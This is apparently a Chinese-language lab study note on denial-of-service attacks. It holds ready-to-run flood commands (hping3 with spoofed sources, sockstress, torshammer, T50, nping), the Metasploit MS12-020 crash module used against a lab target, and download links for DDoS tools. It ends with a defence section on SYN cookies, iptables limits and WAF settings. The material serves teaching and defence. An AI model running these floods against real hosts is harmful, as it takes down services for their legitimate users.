# **什么是拒绝服务攻击**

> 拒绝服务攻击（**Denial-of-Service Attack，简称 `DoS` 攻击**）是一种恶意行为，其核心目标是**破坏目标系统、服务或网络的正常可用性**，使其无法为合法用户提供预期服务。攻击者通过消耗关键资源（如带宽、计算能力、内存等）或利用系统漏洞，导致服务响应缓慢、中断甚至完全瘫痪。

**`核心特征`**

1. **破坏可用性**
   - 不窃取数据，而是阻止合法用户访问服务（如网站无法打开、API无响应）。
2. **资源消耗导向**
   - 耗尽目标资源：网络带宽、CPU、内存、连接数等。
3. **无直接利益获取**
   - 攻击者通常不以获取数据为目的，动机可能是报复、勒索或政治目的。

> `历史`
> **以前：**欠缺技术能力的无赖，我ping死你（最难缠的无赖）
> **现在：**最强大最危险的攻击，攻击方式众多（专业化的要求勒索)，电商网站被勒索、Bill gates僵尸程序, 贩卖和租用肉鸡已经成为黑产中重要的一部分，最终的办法就是拼资源，投资抗D，或者乖乖交保护费

`Anonymous 匿名者`
     **世界最著名的黑客组织，组织结构宽松，人员来自世界各地。以`DDoS`攻击著称的无政府主义者 -亦正亦邪，攻击恐怖组织也攻击政府,宗教机构 ，近些年来涉足政治斗争，成员露面时均带有Guy Fawkes面具，最早的核心成员来自`4chan`图片社区 ，惯常雇佣外围黑客成员发动`DDoS`攻击**

![1753789467547](images/1753789467547.png)

> `口号`We are Anonymous, We are a Legion,We do not forgive, We do not forget,Expect us
>
> 我们是匿名者
> 我们是军团
> 我们不会宽恕
> 我们不会遗忘
> 期待我们吧

------

# **拒绝服务攻击的分类**

## (1)按攻击规模

|         **类型**          |        **攻击源特征**         |                   **技术原理**                    |          **防御难点**          |
| :-----------------------: | :---------------------------: | :-----------------------------------------------: | :----------------------------: |
|    **DoS** (拒绝服务)     |  单点攻击源 (1个IP或少量IP)   |    单一攻击源耗尽目标资源 (带宽、连接数、CPU)     |      IP黑名单即可有效拦截      |
| **DDoS** (分布式拒绝服务) | 分布式僵尸网络 (数百至数万IP) | 海量分布式流量淹没目标 使防御系统无法区分合法请求 | 攻击源分散，需流量清洗或云防护 |

## (2)按攻击方式

|     **类型**      |        **攻击目标**        |                         **核心原理**                         |                  **典型手法**                   |           **特征**            |
| :---------------: | :------------------------: | :----------------------------------------------------------: | :---------------------------------------------: | :---------------------------: |
|    **网络层**     |        网络带宽资源        |                  发送巨量数据包堵塞网络链路                  |    ICMP Flood、UDP Flood、IP Fragment Flood     |    超高流量（Gbps/Tbps级）    |
|    **协议型**     |         协议栈漏洞         |                   利用协议缺陷耗尽系统资源                   | SYN Flood、Ping of Death、 SSL握手洪水、ARP欺骗 |    高频协议请求/畸形数据包    |
|    **应用层**     | 应用服务资源 (CPU/内存/DB) |        高频访问资源密集型接口 或保持长连接占用并发数         |     HTTP Flood、CC攻击、 Slowloris、API滥用     | 低流量但高杀伤力 服务进程僵死 |
| **反射/放大攻击** |     网络带宽+协议漏洞      | 伪造受害者IP向开放服务器请求， 利用响应包＞请求包的特性放大流量 |     DNS放大攻击、NTP放大攻击、 SSDP反射攻击     |      攻击源隐藏+流量放大      |

`以上为个人总结分类，并非标准化分类，仅供参考`

------

# **为什么会被DOS**

![1753790111974](images/1753790111974.png)

## 资源耗尽

> 网络 --> 带宽
> 防火墙 -->  吞吐量、并发连接
> 服务器  -->  CPU、内存、I/O
> 应用 --> 处理请求能力，对OS资源的使用权

## 程序漏洞攻击

> 缓冲区溢出，协议、程序逻辑漏洞，链路上任何一点都可成为目标！！

## 常用攻击连

![1753791636907](images/1753791636907.png)

------

# **拒绝服务实战案例**

## (一)网络&协议Dos

### 1.SYN-Flood`*`

> **`SYN Flood`攻击**是一种经典的**协议型拒绝服务攻击（`DDoS协议型`）**，利用`TCP三次握手`的漏洞耗尽目标服务器资源，使其无法响应正常请求。

**TCP三次握手正常流程：**

![1753792413484](images/1753792413484.png)

```bash
- 第一次握手【客户端】->【服务端】 -->  客户端发起连接请求
- 第二次握手【服务端】->【客户端】 -->  服务器同意连接，服务器发送连接请求
- 第三次握手【客户端】->【服务端】 -->  客户端同意连接
```

**SYN-Flood攻击流程：**

![1753792437653](images/1753792437653.png)

```bash
- 攻击者伪造大量虚假IP，向目标服务器发送SYN包（第一次握手请求）。
- 服务器响应SYN+ACK并等待客户端的ACK（占用连接资源）。
- 攻击者永不回复ACK，导致服务器维护大量半开连接（SYN_RECV状态），直至超时（通常30秒-2分钟）
```

**使用`Hping3`工具模拟攻击**

> `hping3`几乎可以定制发送任何`TCP/IP`数据包，用于测试防火墙、端口扫描、性能测试
>
> 详细说明文档：http://cnhotfire.blog.51cto.com/2042323/698362/
>
> 靶机：windows-server-2003 --> 10.0.0.101
>
> 攻击机：Kali-Linux --> 10.0.0.104

> 在Kali-Linux上执行

```bash
iptables -A OUTPUT -p tcp --tcp-flags RST RST -d <目标主机IP> -j DROP
# 发一个包释放一个连接，这种达不到攻击郊果。
# 要构成攻击效果可以通过iptables限止发送RST包。这样就可以达到攻击效果。
```

![1753794271753](images/1753794271753.png)

> 测试靶机web应用：http://10.0.0.101:81  -> 现在可以正常访问

![1753794471408](images/1753794471408.png)

> 准备在Kali上执行的攻击命令(参数具体含义查询上述说明文档)

```bash
hping3 -c 1000 -d 120 -S -w 64 -p <目标端口> --flood --rand-source <目标IP>
```

> 执行之前开启`WireShark`

![1753794858267](images/1753794858267.png)

> 开始攻击

![1753795146806](images/1753795146806.png)

> 观察靶机的CPU情况，只达到%52，而且网站还可以打开
>
> 这种情况是正常的，因为只有一台攻击机，强度不够
>
> 而且根据TCP三次握手的原理，攻击机收到`SYN-ACK`后长期不回应，服务器会取消连接(超时重传计时器)，所以CPU飙升一段时间后会下降

![1753795225062](images/1753795225062.png)

![1753795260024](images/1753795260024.png)

> 现在观察`WireShark`抓包情况
>
> 大约10秒钟内一共发出420889个包
>
> 源IP是hping3伪造的IP,各不相同（参数里有设置)
>
> 目标端口全部都是81，100%是攻击流量
>
> 大量SYN包，确定是SYN-Flood攻击
>
> 每隔一段时间出现RST，激活超时重传计时器，与上述猜想符合

![1753795988090](images/1753795988090.png)

> 随便打开一个包，发现数据内容都是不明所以的字符串，其他包也是一样

![1753796573763](images/1753796573763.png)

> 其他常用`hping3`命令

`SYN-Flood`

```bash
hping3 -c 1000 -d 120 -S -w 64 -p <目标端口> --flood --rand-source <目标IP>
hping3 -S -P -U -p <目标端口> --flood --rand-source 1.1.1.1 <目标IP>
hping3 -SARFUP -p <目标端口> --flood --rand-source 1.1.1.1 <目标IP>
```

`ICMP-Flood`

```bash
hping3 -q -n -a <伪造源IP> --icmp -d 56 --flood <目标IP>
```

`UDP-Flood`

```bash
hping3 -a <伪造源IP> --udp -s 53 -d 100 -p 53 --flood <目标IP>
```

### 2.IP地址欺骗

![1753803276166](images/1753803276166.png)

`经常用于DoS攻击`

> ```bash
> 1.根据IP头地址寻址 - 伪造IP源地址
> 2.边界路由器过滤
> 3.受害者可能是源、目的地址
> 4.绕过基于地址的验证
> 5.压力测试模拟多用户
> 5.上层协议（TCP序列号）
> ```
>
> 刚才的SYN-Flood就使用了IP地址欺骗，这里不过多赘述

### 3.Smurf攻击

> 世界上最古老的DDoS攻击技术
> 向广播地址发送伪造源地址的ICMP echo Request (ping)包
> LAN所有计算机向伪造源地址返回响应包
> `对现代操作系统几乎无效`（不响应目标为广播的ping)

```bash
hping3 -q -n -a <伪造源IP> --icmp -d 56 --flood <目标IP>
```

### 4.SockStress`*`

> 2008年由 Jack C. Louis 发现，针对TCP服务的拒绝服务攻击
>
> - **消耗被攻击目标系统资源与攻击目标建立大量socket链接**
>
> - **`完成三次握手`，最后的`ACK`包window大小为`0` (客户端<攻击者>不接收数据)，攻击者资源消耗小（CPU、内存、带宽）**
>
> - **异步攻击，单机可拒绝服务高配资源服务器**
>   **Window窗-实现的TCP流控**

使用工具`sockstress`  -> https://github.com/defuse/sockstress 

```bash
./sockstress <目标IP>:<目标端口> <网卡> -d <频率> -p <要攻击的协议>
./sockstress 10.0.0.101:81 eth0 -d 10 -p payloads/http
# -d是微秒内指定，默认为1000000  改成10之后并发带度更快。
```

![1753804384452](images/1753804384452.png)

> 开始攻击

![1753804473799](images/1753804473799.png)

> 攻击成功，CPU飙升到93%，打地站点永久搬家了

![1753804491854](images/1753804491854.png)

![1753804502049](images/1753804502049.png)

> `WireShark`抓包分析

![1753804911632](images/1753804911632.png)

> 攻击者发送了大量零窗口通知，告诉靶机我的缓冲区已满，强制发送方**暂停数据传输**，大大减少了攻击者资源消耗
>
> 也就是表示发送此报文的主机（这里是10.0.0.104）通告其接收窗口为0。即10.0.0.104告诉对方（10.0.0.101）：“我的接收缓冲区已满，暂时不能接收更多数据，请停止发送数据
>
> ![1753805254247](images/1753805254247.png)

`防御措施`

> 直到今天`sockstress`攻击仍然是一种很有效的`DoS`攻击方式
>
> 甶于建立完整的TCP三步握手，因此使用syn cookie防御无效，根本的防御方法是采用白名单（不实际）

**折中对策：限制单位时间内每IP建的TCP连接数**

- 封杀每30秒与80端口建立连接超过10个的IP地址

- ```bash
  iptables -I INPUT -p tcp --dport 80 -m state --state NEW -m recent --set
  ```

- ```bash
  iptables -I INPUT -p tcp --dport 80 -m state --state NEW -m recent --update --seconds 30 --hitcount 10 -j DROP
  ```

### 5.Tear-Drop

`主要针对早期微软操作系统（95、98、3.x、nt)`
**近些年有人发现对2.x版本的android系统、6.0 IOS系统攻击有效**
`原理很有趣`
**使用IP分段偏移值实现分段覆盖，接收端处理分段覆盖时可被拒绝服务**
`攻击效果`
**被攻击者蓝屏、重启、卡死**

![1753845140487](images/1753845140487.png)

![1753845174138](images/1753845174138.png)

---

## (二)放大攻击

### 1.DNS放大`*`

**产生大流量的攻击方法**

> 1.单机的带宽优势 
> 2.巨大单机数量形成的流量汇聚
> 3.利用协议特性实现放大效果的流量

**DNS协议放大效果**

> 查询请求流量小，但响应流量可能非常巨大
>
> ```bash
> dig ANY <domain> @<DNS-IP> #流量放大约8倍
> ```

**攻击原理**

> 伪造源地址为被攻击目标地址，向递归域名查询服务器发起查询 
> `DNS`服务器成为流量放大和实施攻击者，大量`DNS`服务器实现`DDoS`

![1753845767983](images/1753845767983.png)

`dig：`DNS 查询工具，用于获取域名信息。

`ANY：`查询类型，请求返回所有可用记录（如 A、MX、TXT 等）。

`oldboyedu.com：`目标域名。

`@114.114.114.114：`指定 DNS 服务器（国内公共 DNS）。

| **部分**              | **内容**                                  | **说明**                                                     |
| :-------------------- | :---------------------------------------- | :----------------------------------------------------------- |
| **HEADER**            | opcode: QUERY, status: NOERROR, id: 29524 | 操作类型为查询，状态正常（无错误），查询ID为29524            |
|                       | flags: qr rd ra                           | 响应报文(qr)，请求递归(rd)，递归可用(ra)                     |
| **QUESTION SECTION**  | oldboyedu.com. IN ANY                     | 查询域名`oldboyedu.com`的`ANY`类型记录（请求所有记录类型）   |
| **ANSWER SECTION**    | oldboyedu.com. 3600 IN HINFO "RFC8482" "" | 返回一条HINFO记录（主机信息），内容为`RFC8482`（表示遵循安全规范） |
| **OPT PSEUDOSECTION** | EDNS: version 0, udp: 512                 | 使用EDNS协议（扩展DNS），UDP响应最大支持512字节              |
| **统计信息**          | Query time: 308 msec                      | 查询耗时308毫秒                                              |
|                       | SERVER: 114.114.114.114#53 (TCP)          | 通过**TCP协议**与DNS服务器通信（非UDP）                      |
|                       | MSG SIZE revd: 63                         | **响应报文仅63字节**（无放大效果）                           |

**DNS放大攻击原理与Dig实现**

1. **伪造请求**

   - 攻击者伪造**源IP**（设为受害者IP），向开放DNS递归服务器发送小型查询请求（通常使用`ANY`或`TXT`等能触发大响应的记录类型）。

   - **请求包示例**：

     ```
     dig ANY large-target-domain.com @dns-server-ip
     ```

     - 请求包大小：约 **50-60字节**

2. **流量放大**

   - DNS服务器向**伪造的源IP**（受害者）返回大型响应包。
   - **放大倍数** = 响应包大小 / 请求包大小（可达 **50~100倍**）
     - *例：请求60字节 → 响应3000字节（放大50倍）*

3. **流量汇聚**

   - 攻击者控制僵尸网络同时向**大量DNS服务器**发送伪造请求。
   - 海量放大后的流量汇聚到受害者IP，导致网络瘫痪。

> DNS放大攻击需要大量肉鸡，我没有，就不演示了

### 2.SNMP放大

> SNMP（简单网络管理协议）是用于网络设备监控、管理及信息交互的协议，支持远程获取设备状态和故障报警。

**简单网络管理协议**

> ```bash
> Simple Network Management Protocol
> 服务端□ UDP 161 / 162
> 管理站（manager /客户端）、被管理设备（agent /服务端）
> 管理信息数据库(MIB)是一个信息存储库,包含管理代理中的有关配置和性能的数据,按照不同分类,包含分属不同组的多个数据对象
> 每一个节点都有一个对象标识符（OID)来唯一的标识 -IETF定义便准的MIB库/厂家自定义MIB库
> ```

**攻击原理**

> -请求流量小，查询结果返回流量大 -结合伪造源地址实现攻击

### 3.NTP放大

> NTP（网络时间协议）是通过层级服务器架构实现网络中所有设备时间高精度同步的协议，确保时钟一致性。

**发现NTP服务**

```bash
nmap -sU -p 123 1.1.1.1
```

**发现漏洞**

```bash
ntpdc -n -c monlist 1.1.1.1
ntpq -c rv 1.1.1.1
ntpdc -c sysinfo 192.168.20.5
```

![1753847596635](images/1753847596635.png)

**配置文件**

```bash
-/etc/ntp.conf
  restrict -4 default kod nomodify notrap nopeer noquery
  restrict -6 default kod nomodify notrap nopeer noquery
```

**NTP攻击对策**

```bash
# 升级到ntpd 4.2.7p26及以上的版本（默认关闭monlist查询) -手动关闭monlist查询功能
```

---

## (三)应用层Dos

> `应用服务漏洞`
>   -服务代码存在漏洞，遇异常提交数据时程序崩溃
>   -应用处理大量并发请求能力有限，被拒绝的是应用或OS
> `缓冲区溢出漏洞`
>   -向目标函数随机提交数据，特定情况下数据覆盖临近寄存器或内存
>   -影响：远程代码执行、DoS
>   -利用模糊测试方法发现缓冲区溢出漏洞
> `CesarFTP 0.99 服务漏洞`
>   -ftp_fuzz.py # MKD/RMD
>   -MS12-020远程桌面协议DoS漏洞

### 1.CC攻击(快速)

`唯一一个由我国发现地DoS攻击`

> ```bash
> --通过模拟正常用户的合法 HTTP/HTTPS 请求，向目标服务器（尤其是 Web 服务器）发送大量需要复杂计算或资源消耗的请求（如动态页面生成、数据库查询、表单提交等），耗尽服务器的 CPU、内存、数据库连接数等核心资源，最终导致服务器无法响应正常用户的请求，实现 “拒绝服务” 的目的。
> --与传统 DDoS 攻击（如 SYN Flood、UDP Flood）不同，CC 攻击不依赖大量垃圾数据包，而是利用应用层的合法请求特性，更难被传统防火墙或流量清洗设备识别，隐蔽性更强。
> ```

> 故事:2004 年，某毕业生毕业后去绿盟科技面试，因临场发挥不佳被拒。他为了证明自己，决定挑战该企业号称业界最强的抗拒绝服务产品 “黑洞防火墙”，于是开发出了 CC 攻击器的第一个版本。但该版本执行效率不高，功能也不完善。后来CC 攻击不断改进，到 CC-2.0 版本时，已能轻松打垮黑洞，且因其攻击效果强大，开始在黑客社区流传。

> 靶机web应用URL参数中有一个`id`参数，明显执行了SQL语句
>
> ```sql
> select * from news where id=1;
> ```
>
> 执行一次sql查询本身就要耗费一定的资源。
>
> 现在思考一下，如果一秒钟执行10000000次SQL语句，而且要从千万条数据中查询出这一条会如何

![1753878526601](images/1753878526601.png)

> 粘贴URL到`HttpDos`工具中，简单配置后开始攻击

![1753879221794](images/1753879221794.png)

> 此时CPU正常

![1753879322039](images/1753879322039.png)

> 开始攻击，CPU使用率飙升

![1753884128271](images/1753884128271.png)

![1753884112145](images/1753884112145.png)

> 观察`WireShark`，发送了大量`id=1`请求

![1753884414864](images/1753884414864.png)

> 网站也打不开了，CC攻击成功，数据库接收的请求太多了，导致正常用户的请求在排队，有点类似于缓存雪崩

![1753884690766](images/1753884690766.png)

### 2.Slow-HTTP-Test(慢速)

 `源自google`

> -低带宽应用层慢速DoS攻击（相对于CC等快速攻击而言的慢速) 
> -最早由Python编写，跨平台支持`（Linux、win、Cygwin、OSX) `尤其擅长攻击apache、tomcat (几乎百发百中)

`攻击方法`

> 耗尽应用的并发连接池，类似于HTTP层的Syn flood
> HTTP协议默认在服务器全部接收请求之后才开始处理，若客户端发送速度缓慢或不完整，服务器时钟为其保留连接资源池占用，此类大量并发将导致`DoS`

`攻击原理`

> **Slow loris（慢速连接攻击）**
>
> - **原理**：攻击者保持大量 HTTP 连接长时间不完成，占用服务器资源。
> - **实现方式**：
>   - 发送不完整的 HTTP 请求（如 `GET / HTTP/1.1\r\n`），但不发送完整的 `\r\n\r\n` 结束标志。
>   - 定期发送少量数据（如 `X-a: b\r\n`）保持连接存活，但不完成请求。
>   - 耗尽服务器的并发连接数，导致正常用户无法访问。
>
> ---
>
> **Slow POST（慢速 POST 攻击）**
>
> - **原理**：合法但极慢地发送 POST 请求，占用服务器连接。
> - **实现方式**：
>   - 发送合法的 `POST` 请求，但以极低速率发送请求体（如每秒 1 字节）。
>   - 服务器因等待完整数据而保持连接，最终耗尽资源。
>
> ---
>
> **Slow Read（慢速读取攻击）**
>
> - **原理**：合法建立连接，但以极慢速度读取响应，占用服务器资源。
> - **实现方式**：
>   - 发送完整请求，但设置极小的 TCP 接收窗口（如 1 字节）。
>   - 服务器被迫以极低速率发送数据，长时间占用连接。

> 使用`Python`工具脚本：HTTP slow

![1753887185111](images/1753887185111.png)

> 攻击10.0.0.101:99的`apache`站点

![1753887299867](images/1753887299867.png)

> 运行脚本：`torshammer.py`

```bash
python torshammer.py -t <目标IP> -p <目标端口> -r <包拆分数量>
```

```bash
python torshammer.py -t 10.0.0.101 -p 99 -r 5000
```

![1753888018413](images/1753888018413.png)

> 攻击成功，打的站点永久搬家了

![1753888051119](images/1753888051119.png)

> CPU使用率不是没飙升，直接卡死在1%了，死机了

![1753888073887](images/1753888073887.png)

> `WireShark`抓包

![1753889026672](images/1753889026672.png)

> `netstat`分析 : apache一直在等待，无法接收正常用户的请求

![1753889378204](images/1753889378204.png)

### 3.系统漏洞

> 顾名思义，通过操作系统漏洞让服务器崩溃，无法提供服务，达到DOS目的

`ms12-020`

> Metasploit搜索编号

```bash
┌──(root㉿jarway)-[~]
└─# msfconsole
msf6 > search MS12-020
```

![1753891061082](images/1753891061082.png)

> 使用攻击模式

```bash
msf6 > use 1
```

> 查询参数信息

```bash
msf6 auxiliary(dos/windows/rdp/ms12_020_maxchannelids) > info
```

![1753891137492](images/1753891137492.png)

> 设置参数

```bash
set RHOSTS 10.0.0.101
```

![1753891179720](images/1753891179720.png)

> 开始攻击

```bash
msf6 auxiliary(dos/windows/rdp/ms12_020_maxchannelids) > run
```

![1753891226080](images/1753891226080.png)

> 服务器蓝屏

![1753891246915](images/1753891246915.png)

---

# **其他工具**

> **Slowhttptest**（慢速攻击测试）
>
> - **类型**：应用层（Layer 7）攻击模拟
> - **攻击方式**：
>   - Slowloris（不完整HTTP请求）
>   - Slow POST（低速发送POST数据）
>   - Slow Read（极小TCP窗口读取响应）
> - **防御建议**：限制连接超时时间、单IP并发数。

> **XOIC**（多协议DDoS工具）
>
> - **协议支持**：TCP/HTTP/UDP/ICMP
>
> - **攻击模式**：
>
>   - `Test`（测试）、`Normal`（常规）、`DoS Attack`（拒绝服务）
>
> - **获取方式**：
>
>   ```bash
>   git clone git://git.code.sf.net/p/xoic/code xoic-code
>   ```
>
> - **注**：项目已归档，[官网文档](https://xoicdoser.wordpress.com/)仅供参考。

> **HULK**（HTTP洪水攻击）
>
> - **语言**：Python
> - **特点**：
>   - 生成随机唯一请求路径，绕过缓存
>   - 耗尽服务器资源池
> - **下载**：
>   [HULK.zip](https://packetstormsecurity.com/files/download/112856/hulk.zip)

> **GoldenEye**（HTTP/HTTPS攻击）
>
> - **语言**：Python
>
> - **特点**：
>
>   - 随机User-Agent + Keep-Alive长连接
>   - 避免缓存命中
>
> - **使用**：
>
>   ```
>   ./goldeneye.py http://target.com -w 50 -m random  # -w: 工作线程数
>   ```

> **DDOSIM**（僵尸网络模拟）
>
> - **攻击层**：应用层（Layer 7）
> - **功能**：
>   - 伪造随机IP发起HTTP/SMTP攻击
>   - 支持正常/畸形请求混合攻击
> - **类型**：TCP连接洪水、SMTP DDoS

> **LAND攻击**（自反DoS）
>
> - **原理**：伪造源IP=目标IP的SYN包，导致目标自我应答
>
> - **实现**：
>
>   ```
>   hping3 -n -a 1.1.1.1 -S -d 100 -p 80 --flood 1.1.1.1
>   # -a: 伪造源IP | -S: SYN标志
>   ```

> **TCP全连接DoS**
>
> - **工具**：`nping` (Nmap套件)
>
> - **命令**：
>
>   ```
>   nping --tcp-connect --rate=10000 -c 1000000000 -q 1.1.1.1
>   # --rate: 每秒数据包数 | -c: 总次数
>   ```

> **公网IP查询**
>
> - **命令**：
>
>   ```
>   nping --echo-client "public" echo.nmap.org --udp
>   ```

> **Siege**（HTTP压力测试）
>
> - **功能**：模拟多用户并发访问
>
> - **常用命令**：
>
>   ```
>   siege -g http://1.1.1.1/a.php        # 扫描Banner
>   siege -i -c 1000 <单个URL或者-f url.txt> -A "siegehttp" -vv  # 多URL攻击
>   ```
>
> - **配置文件**：`/etc/siege/urls.txt`

> **T50**（混合协议压力测试）
>
> - **特点**：支持多种协议混合洪水攻击
>
> - **示例**：
>
>   ```
>   t50 1.1.1.1 --flood --turbo -S --protocol TCP --dport 80
>   t50 1.1.1.1 --flood --turbo -S TCP UDP OSPF EIGRP --dport 22
>   ```

> **Nmap**（DoS检测脚本）
>
> - **查找脚本**：
>
>   ```
>   grep dos /usr/share/nmap/scripts/script.db | cut -d "\"" -f 2
>   ```

> **匿名者（Anonymous）常用工具**
>
> | 工具       | 类型           | 说明                       |
> | :--------- | :------------- | :------------------------- |
> | **LOIC**   | HTTP/UDP洪水   | 图形化界面，支持志愿者协同 |
> | **HOIC**   | HTTP洪水增强版 | 可绕过基础防御             |
> | **DDoSer** | Windows工具    | 简单易用的流量生成器       |

---

# **DDoS防御体系**

## (1) 基础设施层防护

| **技术**        | **实现方案**                                                 | **对抗攻击类型**     |
| :-------------- | :----------------------------------------------------------- | :------------------- |
| **带宽扩容**    | - 预留30%以上带宽冗余 - 与ISP签订弹性带宽合约（攻击时自动扩容） | 网络层洪水攻击       |
| **Anycast网络** | - 部署Anycast节点（Cloudflare/Akamai） - 将攻击流量分散到全球边缘节点 | 所有大流量攻击       |
| **BGP黑洞路由** | - 配置：`router bgp <AS号>` → `neighbor <ISP_IP> route-map BLACKHOLE in` - 被攻击IP自动转入黑洞 | 超大规模DDoS（止损） |

## (2) 网络/传输层防护

```mermaid
graph LR
A[入口流量] --> B{流量清洗中心}
B -->|合法流量| C[业务服务器]
B -->|攻击流量| D[清洗集群]
D -->|指纹分析| E[SYN Cookie]
D -->|速率限制| F[ICMP/UDP丢弃]
D -->|IP信誉库| G[实时黑名单]
```

- **关键技术：**

  - **SYN Cookie防御**

    ```bash
    # Linux内核启用
    sysctl -w net.ipv4.tcp_syncookies=1
    sysctl -w net.ipv4.tcp_max_syn_backlog=2048  # 半连接队列扩容
    ```

  - **协议栈加固**

    ```bash
    # 抵抗ICMP/UDP洪水
    iptables -A INPUT -p icmp --icmp-type echo-request -m limit --limit 1/s -j ACCEPT
    iptables -A INPUT -p udp --dport 53 -m state --state NEW -m recent --set --name DNS
    iptables -A INPUT -p udp --dport 53 -m state --state NEW -m recent --update --seconds 10 --hitcount 5 --name DNS -j DROP
    ```

  - **IP信誉系统**
    对接威胁情报平台（如AlienVault OTX），自动封禁恶意ASN。

## (3) 应用层防护

| **攻击类型**   | **防御方案**                                                 |
| :------------- | :----------------------------------------------------------- |
| **CC攻击**     | - 人机验证：部署Google reCAPTCHA v3 - 动态令牌：请求必须携带JS计算的加密Token |
| **Slowloris**  | - 限制最小传输速率： `nginx.conf`: `client_body_timeout 5s; client_header_timeout 5s;` |
| **HTTP Flood** | - WAF规则： `if (http.request_count > 1000) { challenge reCAPTCHA; }` |
| **API滥用**    | - 按API端点限流： `location /api/ { limit_req zone=api burst=10 nodelay; }` |

## (4) 特定攻击专项防御

**反射放大攻击防御**

```bash
# 关闭开放服务响应（以NTP为例）
# /etc/ntp.conf
restrict default noquery  # 禁止公共monlist查询
disable monitor           # 关闭监控功能
```

**SockStress攻击防御**

```bash
# 限制单IP并发连接数
iptables -A INPUT -p tcp --syn --dport 80 -m connlimit --connlimit-above 50 -j REJECT
```

**应用漏洞DoS**

- **代码级防护：**
  - 输入验证：过滤非常规参数（如`id=NaN`）
  - 资源隔离：单请求CPU/内存配额（Docker cgroups）
  - 异步处理：耗时操作队列化（Celery+RabbitMQ）

## (5) 云原生防御体系

```bash
# AWS Shield Advanced配置示例
aws shield create-protection --name MyWebApp \
  --resource-arn arn:aws:cloudfront::1234567890:distribution/E123456789ABCD
aws wafv2 create-web-acl \
  --rate-based-rule 'Limit=2000,Action=Block' \
  --managed-rule-groups 'AWSManagedRulesCommonRuleSet'
```

| **云服务商**   | **防御方案**                 | **特点**                        |
| :------------- | :--------------------------- | :------------------------------ |
| **AWS**        | Shield Advanced + WAF        | 深度集成ELB/CloudFront          |
| **Cloudflare** | Magic Transit + DDoS防护引擎 | 全球Anycast网络，Tbps级清洗能力 |
| **阿里云**     | DDoS高防IP+WAF3.0            | 中国本土优化，支持BGP引流       |

## (6) 主动监测与响应

- **攻击发现：**

  ```bash
  # NetFlow分析工具（检测流量突变）
  nfdump -R /var/log/netflow -s record/bytes -n 10 -O bytes
  ```

- **自动化响应：**

  ```bash
  # 伪代码：自动触发清洗脚本
  if traffic > 10Gbps and syn_ratio > 90%:
      activate_clean_system()
      alert_soc_team("SYN Flood Detected!")
  ```